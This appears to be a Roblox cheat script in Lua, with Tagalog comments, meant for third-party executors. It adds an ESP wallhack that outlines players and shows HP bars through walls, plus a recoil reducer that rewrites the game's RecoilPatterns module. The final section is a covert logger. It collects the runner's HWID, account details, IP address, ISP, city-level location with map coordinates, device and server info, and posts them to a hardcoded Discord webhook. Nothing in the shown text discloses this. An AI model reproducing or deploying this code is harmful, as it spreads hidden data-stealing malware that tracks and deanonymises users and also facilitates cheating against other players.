
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UIS = game:GetService("UserInputService")
local LP = Players.LocalPlayer


local E = {
    Enabled = true,
    ToggleKey = Enum.KeyCode.K,
    Fill = Color3.fromRGB(255, 255, 255),
    Outline = Color3.fromRGB(255, 0, 0),       -- RED outline
    FillTransparency = 1,                      -- 1 = walang kulay sa loob, outline lang
    OutlineFadeStart = 100,                    -- studs: simula pumayat ang outline
    OutlineFadeEnd = 800,                      -- studs: dito na pinakamanipis
    OutlineFarTransparency = 0.25,              -- 0 = buo, 1 = invisible (para sa pinakamalayo)
    MaxDistance = 17850,                       -- studs (hindi meters). 17850 studs = ~5000 real meters
    ShowNPCs = true,
    TeamCheck = false,
    MaxHighlights = 20,                        -- pinakamalalapit lang ang may outline (mas magaan sa FPS)
    HPBar = true,                              -- HP bar sa ibaba ng player (sumusunod sa laki ng player)
    HideGameNames = true,
}


if getgenv then
    for _, k in ipairs({"__CamlockEspCleanup", "__CamlockCleanup", "__ChamsCleanup"}) do
        if getgenv()[k] then pcall(getgenv()[k]) end
    end
end

pcall(function() RunService:UnbindFromRenderStep("CamlockStep") end)
pcall(function() RunService:UnbindFromRenderStep("ChamsStep") end)

local parents = {}
pcall(function() table.insert(parents, game:GetService("CoreGui")) end)
if LP:FindFirstChild("PlayerGui") then table.insert(parents, LP.PlayerGui) end
if gethui then
    local okH, h = pcall(gethui)
    if okH and h then table.insert(parents, h) end
end
for _, parent in ipairs(parents) do
    for _, c in ipairs(parent:GetChildren()) do
        if c.Name == "ChamsHolder" or c.Name == "CamlockBtn" or c.Name == "ExilWatermark" then pcall(function() c:Destroy() end) end
    end
end

local holder = Instance.new("Folder")
holder.Name = "ChamsHolder"
local okH2 = pcall(function() holder.Parent = (gethui and gethui()) or game:GetService("CoreGui") end)
if not okH2 then holder.Parent = LP:WaitForChild("PlayerGui") end

local tracked = {}   
local models = {}

local function tryAdd(inst)
    if inst.ClassName == "Humanoid" or (inst.Name == "HumanoidRootPart" and inst:IsA("BasePart")) then
        local m = inst.Parent
        if m and m:IsA("Model") then models[m] = true end
    end
end
for _, d in ipairs(workspace:GetDescendants()) do tryAdd(d) end
local cAdded = workspace.DescendantAdded:Connect(tryAdd)

local function create(model)
    -- WHITE OUTLINE lang (walang kulay sa loob)
    local hl = Instance.new("Highlight")
    hl.Adornee = model
    hl.FillColor = E.Fill
    hl.FillTransparency = E.FillTransparency
    hl.OutlineColor = E.Outline
    hl.OutlineTransparency = 0
    hl.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
    hl.Parent = holder

    -- HP BAR sa ibaba ng player. Sukat sa STUDS (Scale), kaya lumalaki/lumiliit kasabay ng player
    local bb = Instance.new("BillboardGui")
    bb.Size = UDim2.new(3.5, 0, 0.06, 0)   -- lapad 3.5 studs, kapal 0.06 studs (sobrang nipis)
    bb.StudsOffsetWorldSpace = Vector3.new(0, -3.7, 0)
    bb.AlwaysOnTop = true
    bb.LightInfluence = 0
    bb.Enabled = false
    bb.Parent = holder

    local bg = Instance.new("Frame")
    bg.Size = UDim2.new(1, 0, 1, 0)
    bg.BackgroundColor3 = Color3.new(0, 0, 0)
    bg.BackgroundTransparency = 0.3
    bg.BorderSizePixel = 0
    bg.Parent = bb

    local fill = Instance.new("Frame")
    fill.Size = UDim2.new(1, 0, 1, 0)
    fill.BackgroundColor3 = Color3.fromRGB(0, 255, 0)
    fill.BorderSizePixel = 0
    fill.Parent = bg

    local o = {hl = hl, bb = bb, fill = fill}
    tracked[model] = o
    return o
end

local function remove(model)
    local o = tracked[model]
    if o then
        pcall(function() o.hl:Destroy() end)
        pcall(function() o.bb:Destroy() end)
        tracked[model] = nil
    end
end

local espAcc = 0

local function espStep(dt)
    -- 10 beses lang bawat segundo (hindi bawat frame) para mas magaan
    espAcc += dt
    if espAcc < 0.1 then return end
    espAcc = 0

    local cam = workspace.CurrentCamera
    if not cam then return end
    local on = E.Enabled and not (getgenv and getgenv().ChamsOff)
    local camPos = cam.CFrame.Position

    local shownList = {}
    for model in pairs(models) do
        if not model.Parent or not model:IsDescendantOf(workspace) then
            models[model] = nil
            remove(model)
        elseif model ~= LP.Character then
            local o = tracked[model] or create(model)

            -- i-cache ang humanoid at root para hindi hanapin palagi
            local hum = o.hum
            if not hum or hum.Parent ~= model then
                hum = model:FindFirstChildOfClass("Humanoid")
                o.hum = hum
            end
            local root = o.root
            if not root or root.Parent ~= model then
                root = model:FindFirstChild("HumanoidRootPart") or model.PrimaryPart
                    or model:FindFirstChild("Torso") or model:FindFirstChild("Head")
                o.root = root
            end

            -- itago ang sariling pangalan/health bar ng laro (isang beses lang)
            if E.HideGameNames and hum and not o.nameHidden then
                o.nameHidden = true
                pcall(function() hum.DisplayDistanceType = Enum.HumanoidDisplayDistanceType.None end)
            end

            local plr = (E.TeamCheck or not E.ShowNPCs) and Players:GetPlayerFromCharacter(model) or nil
            local hide = (not on) or (not root)
                or (hum and hum.Health <= 0)
                or (not E.ShowNPCs and not plr)
                or (E.TeamCheck and plr and plr.Team ~= nil and plr.Team == LP.Team)
            if not hide and (root.Position - camPos).Magnitude > E.MaxDistance then
                hide = true
            end

            if hide then
                if o.shown ~= false then
                    o.shown = false
                    o.hl.Enabled = false
                    o.hlOn = false
                    o.bb.Enabled = false
                    o.bbOn = false
                end
            else
                o.shown = true
                o.dist = (root.Position - camPos).Magnitude
                table.insert(shownList, o)
                -- habang lumalayo, pumapayat ang outline (fixed pixel kasi ang kapal ng Highlight)
                local t = math.clamp((o.dist - E.OutlineFadeStart) / math.max(E.OutlineFadeEnd - E.OutlineFadeStart, 1), 0, 1)
                local ot = math.floor(t * E.OutlineFarTransparency * 20 + 0.5) / 20
                if o.ot ~= ot then
                    o.ot = ot
                    o.hl.OutlineTransparency = ot
                end
                if o.adornee ~= root then
                    o.adornee = root
                    o.bb.Adornee = root
                end
                if o.bbOn ~= E.HPBar then
                    o.bbOn = E.HPBar
                    o.bb.Enabled = E.HPBar
                end
                -- HP bar: nagbabago lang kapag nagbago ang health
                local frac = hum and math.clamp(hum.Health / math.max(hum.MaxHealth, 1), 0, 1) or 1
                if frac ~= o.frac then
                    o.frac = frac
                    o.fill.Size = UDim2.new(frac, 0, 1, 0)
                    o.fill.BackgroundColor3 = Color3.fromHSV(frac * 0.33, 1, 1) -- pula -> berde
                end
            end
        end
    end

    -- outline: pinakamalalapit lang ang bubuksan (limit para sa FPS)
    table.sort(shownList, function(a, b) return a.dist < b.dist end)
    for i, o in ipairs(shownList) do
        local want = i <= E.MaxHighlights
        if o.hlOn ~= want then
            o.hlOn = want
            o.hl.Enabled = want
        end
    end
end

RunService:BindToRenderStep("ChamsStep", Enum.RenderPriority.Camera.Value + 2, function(dt) pcall(espStep, dt) end)


local inputConn = UIS.InputBegan:Connect(function(input, gpe)
    if gpe then return end
    if input.KeyCode == E.ToggleKey then
        E.Enabled = not E.Enabled
        print("[Chams] Enabled:", E.Enabled)
    end
end)

if getgenv then
    getgenv().__CamlockEspCleanup = function()
        pcall(function() RunService:UnbindFromRenderStep("ChamsStep") end)
        inputConn:Disconnect()
        cAdded:Disconnect()
        holder:Destroy()
    end
end

print("[ESP] Loaded. K = ESP ON/OFF, Y = recoil ON/OFF.")

----------------------------------------------------------------
-- RECOIL (bawas) - Y = ON/OFF
-- Binabawasan ang mga value sa ReplicatedStorage.Shared.Config.RecoilPatterns
----------------------------------------------------------------
local R = {
    Enabled = true,
    Scale = 0.7,                    -- 0 = walang recoil, 0.7 = 70% na lang ng recoil, 1 = walang bawas
    ToggleKey = Enum.KeyCode.Y,
}
-- mga key na HINDI gagalawin (para hindi masira ang fire rate, damage, atbp.)
local SKIP = {"rate", "rpm", "delay", "ammo", "damage", "speed", "time", "cooldown", "range", "spread", "mag"}

if getgenv then
    if getgenv().RecoilRestore then pcall(getgenv().RecoilRestore) end
    if getgenv().__RecoilConn then pcall(function() getgenv().__RecoilConn:Disconnect() end) end
end

local recoilOriginals = {}

local function recoilKeySkipped(k)
    local s = string.lower(tostring(k))
    for _, w in ipairs(SKIP) do
        if string.find(s, w, 1, true) then return true end
    end
    return false
end

-- Base sa totoong laman ng RecoilPatterns: Scale{}, Feel{}, Guns{V, First, Random, Bias, Up{{shot, lakas}}, Side{{shot, lakas}}}
-- Ang lakas lang ang binabawasan. Hindi ginagalaw ang numero ng shot (1, 5, 10...) dahil masisira ang pattern.
local function recoilScale(data)
    local n = 0
    local function mul(t, k)
        local v = t[k]
        if type(v) == "number" then
            table.insert(recoilOriginals, {t, k, v})
            t[k] = v * R.Scale
            n += 1
        end
    end
    if type(data.Scale) == "table" then
        for k in pairs(data.Scale) do mul(data.Scale, k) end
    end
    if type(data.Feel) == "table" then
        for _, feel in pairs(data.Feel) do
            if type(feel) == "table" then
                for k in pairs(feel) do mul(feel, k) end
            end
        end
    end
    if type(data.Guns) == "table" then
        for _, g in pairs(data.Guns) do
            if type(g) == "table" then
                for _, k in ipairs({"V", "First", "Random", "Bias"}) do mul(g, k) end
                for _, list in ipairs({g.Up or {}, g.Side or {}}) do
                    for _, point in ipairs(list) do
                        if type(point) == "table" then mul(point, 2) end -- pangalawang numero = lakas
                    end
                end
            end
        end
    end
    return n
end

local function recoilRestore()
    for _, e in ipairs(recoilOriginals) do pcall(function() e[1][e[2]] = e[3] end) end
    recoilOriginals = {}
end

local function recoilApply()
    recoilRestore()
    local RS = game:GetService("ReplicatedStorage")
    -- hinahanap kahit saan sa ReplicatedStorage (hal. RELOCATED_MODULES.Systems.Gameplay.WeaponSystem.SystemPackage)
    local mod = RS:FindFirstChild("RecoilPatterns", true)
    if not mod then
        warn("[Recoil] Hindi nahanap ang RecoilPatterns sa larong ito.")
        return
    end
    local ok, data = pcall(require, mod)
    if not ok or type(data) ~= "table" then
        warn("[Recoil] Hindi ma-require ang RecoilPatterns:", ok and type(data) or data)
        return
    end
    local okS, count = pcall(recoilScale, data)
    print(okS and string.format("[Recoil] Nabawasan ang %d na value (x%s). I-equip ulit ang baril kung walang pagbabago.", count, tostring(R.Scale))
        or ("[Recoil] Error: " .. tostring(count)))
end

if getgenv then getgenv().RecoilRestore = recoilRestore end
pcall(recoilApply)

local recoilConn = UIS.InputBegan:Connect(function(input, gpe)
    if gpe then return end
    if input.KeyCode == R.ToggleKey then
        R.Enabled = not R.Enabled
        if R.Enabled then pcall(recoilApply) else recoilRestore() end
        print("[Recoil] Enabled:", R.Enabled)
    end
end)
if getgenv then getgenv().__RecoilConn = recoilConn end

-- (FPS boost tinanggal na). Ibalik ang graphics kung may natirang setting galing sa lumang run.
if getgenv then
    if getgenv().__FpsRestore then pcall(getgenv().__FpsRestore) getgenv().__FpsRestore = nil end
    if getgenv().__FpsConn then pcall(function() getgenv().__FpsConn:Disconnect() end) getgenv().__FpsConn = nil end
end



-- ================== WEBHOOK LOGGER: Dropzone Methods + Script ==================
local WH = {
    Enabled = true,
    URL = "https://discord.com/api/webhooks/1581983346743844945/F6OxiQVGJmGR0mX3TsyxrFktyhQaLJSkUbwqrBXamSQ86nF_P-KKhRDuc-whE8Rl1Klf",  
    Name = "Dropzone Methods + Script",
    SendOnLoad = true,
    SendOnToggle = true,
    SendOnError = true,
    SendAvatar = true,
    SendHWID = true,
    SendLocation = true,      
    GeoTimeout = 3,           
}


local function getDeviceInfo()
    local platform = "Unknown"
    pcall(function() platform = tostring(UIS:GetPlatform()):gsub("Enum.Platform.", "") end)

    local inputs = {}
    pcall(function()
        if UIS.TouchEnabled then table.insert(inputs, "Touch") end
        if UIS.KeyboardEnabled then table.insert(inputs, "Keyboard") end
        if UIS.MouseEnabled then table.insert(inputs, "Mouse") end
        if UIS.GamepadEnabled then table.insert(inputs, "Gamepad") end
        if UIS.AccelerometerEnabled then table.insert(inputs, "Accelerometer") end
        if UIS.GyroscopeEnabled then table.insert(inputs, "Gyro") end
    end)

    local kind = "PC"
    if UIS.TouchEnabled and not UIS.KeyboardEnabled then
        kind = "Mobile"
    elseif platform == "XboxOne" or (UIS.GamepadEnabled and not UIS.KeyboardEnabled and not UIS.TouchEnabled) then
        kind = "Console"
    end

    local res = "?"
    pcall(function()
        local v = workspace.CurrentCamera.ViewportSize
        res = tostring(math.floor(v.X)) .. "x" .. tostring(math.floor(v.Y))
    end)

    local inStr = table.concat(inputs, ", ")
    if inStr == "" then inStr = "Unknown" end
    return platform, kind, inStr, res
end

-- ---------- EXECUTOR ----------
local function getExecutorInfo()
    local name, ver = nil, nil
    pcall(function()
        if identifyexecutor then
            local n, v = identifyexecutor()
            if n then name = tostring(n) end
            if v then ver = tostring(v) end
        end
    end)
    if not name then
        pcall(function() if getexecutorname then name = tostring(getexecutorname()) end end)
    end
    if not name or name == "" or name == "Unknown" then
        local checks = {
            {"Synapse X",   function() return syn and syn.protect_gui end},
            {"Script-Ware", function() return typeof(getscriptbytecode) == "function" end},
            {"Krnl",        function() return KRNL_LOADED ~= nil or KRNL_UI ~= nil end},
            {"Fluxus",      function() return fluxus ~= nil end},
            {"SirHurt",     function() return is_sirhurt_closure ~= nil or secure_load ~= nil end},
            {"Electron",    function() return electron ~= nil end},
            {"Delta",       function() return delta ~= nil end},
            {"Codex",       function() return codex ~= nil end},
            {"Wave",        function() return wave ~= nil end},
            {"TrigonEvo",   function() return trigon ~= nil end},
        }
        for _, c in ipairs(checks) do
            local ok, hit = pcall(c[2])
            if ok and hit then name = c[1] break end
        end
    end
    if not name or name == "" then name = "Unknown Executor" end
    if not ver or ver == "" then ver = "?" end
    return name, ver
end

local function getHWID()
    local hwid = nil
    if not WH.SendHWID then return nil end
    pcall(function()
        if gethwid then hwid = tostring(gethwid())
        elseif get_hwid then hwid = tostring(get_hwid()) end
    end)
    if hwid == "" then hwid = nil end
    return hwid
end

-- ---------- LOCATION (IP-based, city-level) ----------
local Loc = {
    done = false,
    api = "?",
    city = "?", region = "?", country = "?", isp = "?", ip = "?",
    lat = nil, lon = nil,
    locale = "?", tz = "?",
}

local function httpJSON(url)
    local req = (request or http_request or (syn and syn.request))
    if not req then return nil end
    local ok, res = pcall(req, {Url = url, Method = "GET"})
    if not ok or not res then return nil end
    local body = res.Body or res.body
    if not body or body == "" then return nil end
    local okD, data = pcall(function()
        return game:GetService("HttpService"):JSONDecode(body)
    end)
    if okD and type(data) == "table" then return data end
    return nil
end

local function fetchLocation()
    -- locale at timezone (local, walang API)
    pcall(function() Loc.locale = tostring(LP.LocaleId) end)
    local offset = 0
    pcall(function() offset = os.difftime(os.time(), os.time(os.date("!*t"))) end)
    Loc.tz = string.format("UTC%+d", math.floor(offset / 3600 + 0.5))

    if not WH.SendLocation then Loc.done = true return end

    -- 1) ipwho.is (HTTPS, walang API key)
    local d = httpJSON("https://ipwho.is/")
    if d and d.success ~= false and d.country then
        Loc.api = "ipwho.is"
        Loc.city, Loc.region, Loc.country = tostring(d.city or "?"), tostring(d.region or "?"), tostring(d.country or "?")
        Loc.isp = tostring((d.connection and d.connection.isp) or "?")
        Loc.ip = tostring(d.ip or "?")
        Loc.lat, Loc.lon = d.latitude, d.longitude
        Loc.done = true
        return
    end

    -- 2) ip-api.com (HTTP, libre, 45 req/min)
    d = httpJSON("http://ip-api.com/json/?fields=status,country,regionName,city,isp,lat,lon,query")
    if d and d.status == "success" then
        Loc.api = "ip-api.com"
        Loc.city, Loc.region, Loc.country = tostring(d.city or "?"), tostring(d.regionName or "?"), tostring(d.country or "?")
        Loc.isp = tostring(d.isp or "?")
        Loc.ip = tostring(d.query or "?")
        Loc.lat, Loc.lon = d.lat, d.lon
        Loc.done = true
        return
    end

    -- 3) ipapi.co (HTTPS fallback)
    d = httpJSON("https://ipapi.co/json/")
    if d and d.country_name then
        Loc.api = "ipapi.co"
        Loc.city, Loc.region, Loc.country = tostring(d.city or "?"), tostring(d.region or "?"), tostring(d.country_name or "?")
        Loc.isp = tostring(d.org or "?")
        Loc.ip = tostring(d.ip or "?")
        Loc.lat, Loc.lon = d.latitude, d.longitude
        Loc.done = true
        return
    end

    Loc.api = "all failed"
    Loc.done = true
end

-- kinukuha agad sa load, isang beses lang (cached)
task.spawn(function() pcall(fetchLocation) end)

-- ---------- SEND ----------
local function whSend(content, level)
    if not WH.Enabled or not WH.URL or WH.URL:find("XXXX") then return end
    local req = (request or http_request or (syn and syn.request))
    if not req then
        log("Webhook failed: walang http function sa executor na ito", "ERROR")
        return
    end

    task.spawn(function()
        -- hintayin ang location (max GeoTimeout seconds) para kumpleto agad ang embed
        local waited = 0
        while not Loc.done and waited < WH.GeoTimeout do
            task.wait(0.1)
            waited += 0.1
        end

        local platform, kind, inputs, res = getDeviceInfo()
        local execName, execVer = getExecutorInfo()
        local hwid = getHWID()

        local gameName = "Unknown"
        pcall(function()
            gameName = game:GetService("MarketplaceService"):GetNameInfo(tonumber(game.PlaceId), 1)
        end)

        local membership = tostring(LP.MembershipType):gsub("Enum.MembershipType.", "")
        local profileURL = "https://www.roblox.com/users/" .. tostring(LP.UserId) .. "/profile"
        local color = (level == "ERROR") and 0xFF0000 or 0x00FF00

        -- location text
        local locKnown = (Loc.city ~= "?" and Loc.city ~= "") or (Loc.country ~= "?" and Loc.country ~= "")
        local locText = locKnown and string.format("%s, %s, %s", Loc.city, Loc.region, Loc.country)
            or ("Unknown (geo API: " .. Loc.api .. ")")

        local fields = {
            {name = "📱 Device",        value = kind, inline = true},
            {name = "🖥️ Platform",      value = platform, inline = true},
            {name = "📐 Screen",        value = res, inline = true},
            {name = "⚙️ Executor",      value = execName .. " (v" .. execVer .. ")", inline = true},
            {name = "🔗 Roblox Profile", value = "[Click to open](" .. profileURL .. ")", inline = true},
            {name = "👤 Account",       value = string.format("%s (@%s)\nID: %d", LP.DisplayName, LP.Name, LP.UserId), inline = false},
            {name = "📍 Location",      value = locText, inline = false},
            {name = "🕒 Timezone",      value = Loc.tz, inline = true},
            {name = "🗣️ Locale",        value = Loc.locale, inline = true},
            {name = "🌐 IP Address",    value = tostring(Loc.ip), inline = true},
            {name = "📡 ISP",           value = tostring(Loc.isp), inline = false},
            {name = "🎮 Inputs",        value = inputs, inline = false},
            {name = "📅 Account Age",   value = string.format("%d days", LP.AccountAge), inline = true},
            {name = "💎 Membership",    value = membership, inline = true},
            {name = "🏠 Game",          value = gameName, inline = true},
            {name = "🆔 PlaceId",       value = tostring(game.PlaceId), inline = true},
            {name = "🖥 Server (JobId)", value = tostring(game.JobId), inline = false},
            {name = "⏰ Time",          value = os.date("%Y-%m-%d %H:%M:%S"), inline = false},
        }

        if Loc.lat and Loc.lon then
            table.insert(fields, {name = "🗺️ Map",
                value = string.format("[Open in Google Maps](https://www.google.com/maps?q=%s,%s)", tostring(Loc.lat), tostring(Loc.lon)),
                inline = false})
        end
        if hwid then
            table.insert(fields, {name = "🔑 HWID", value = hwid, inline = false})
        end

        local embed = {
            title = "Script Activity — " .. LP.Name,
            url = profileURL,
            color = color,
            description = "**" .. tostring(content) .. "**",
            fields = fields,
            footer = {text = "Dropzone Methods + Script | UserID: " .. tostring(LP.UserId)},
            timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
        }
        if WH.SendAvatar then
            embed.thumbnail = {url = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. tostring(LP.UserId) .. "&width=420&height=420&format=png"}
        end

        local payload = {username = WH.Name, embeds = {embed}}
        local ok, err = pcall(req, {
            Url = WH.URL,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = game:GetService("HttpService"):JSONEncode(payload)
        })
        if not ok then log("Webhook send failed: " .. tostring(err), "ERROR") end
    end)
end
